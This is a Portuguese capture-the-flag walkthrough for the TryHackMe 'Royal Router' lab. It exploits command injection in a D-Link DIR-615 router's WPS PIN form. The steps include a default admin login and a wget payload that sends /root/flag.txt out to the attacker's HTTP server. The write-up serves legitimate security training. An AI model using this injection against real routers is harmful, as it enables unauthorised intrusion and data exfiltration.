# Royal Router - guia de resolução

Sala: [Royal Router](https://tryhackme.com/room/hfb1royalrouter) · Tipo: Challenge · Dificuldade: Hard

Use a Kali local conectada à VPN do TryHackMe e inicie somente a Lab Machine. Substitua `<IP>` e `<KALI_IP>` pelos endereços atuais.

## 1. Identificar o roteador e a função WPS

```bash
nmap -Pn -sC -sV -p 80,22 <IP>
curl -I http://<IP>/
```

A interface HTTP apresenta um D-Link DIR-615, hardware C2 e firmware 3.03WW. Autentique-se no painel com o usuário padrão `admin` e senha vazia. Em **WPS**, abra a função de conexão por PIN. Intercepte o envio com Burp Suite ou com as ferramentas de rede do navegador e envie a requisição para o Repeater. O formulário usa `POST /set_sta_enrollee_pin.cgi`; preserve os demais campos e cookies, alterando somente `set_sta_enrollee_pin`.

## 2. Confirmar a injeção de comando

Na Kali, inicie um servidor HTTP que mostre as requisições recebidas:

```bash
python3 -m http.server 8080
```

No campo do PIN, teste a execução de `wget http://<KALI_IP>:8080/prova`. Ao editar o corpo `application/x-www-form-urlencoded` diretamente, espaços aparecem como `+`. Envie a requisição e confirme `GET /prova` no log da Kali.

A injeção admite substituição de comando do shell. Use `$(ls /root/)` no caminho da URL para observar, nos logs do servidor, os nomes dos arquivos em `/root`. Em seguida, use `$(cat /root/flag.txt)` para que o conteúdo do arquivo apareça no caminho da requisição:

```text
set_sta_enrollee_pin=wget+http://<KALI_IP>:8080/$(cat+/root/flag.txt)
```

A resposta HTTP do roteador pode não mostrar a saída do comando; leia a linha `GET` recebida no servidor da Kali. Decodifique a URL se necessário e copie exatamente o valor da flag.

Resposta: `THM{EXF...}`

## Perguntas e respostas mascaradas

| # | Pergunta | Resposta mascarada |
| --- | --- | --- |
| 1 | What is the flag? | `THM{EXF...}` |

## Arquivos auxiliares

Nenhum arquivo auxiliar local é necessário; o servidor HTTP da Kali e a requisição capturada são suficientes.
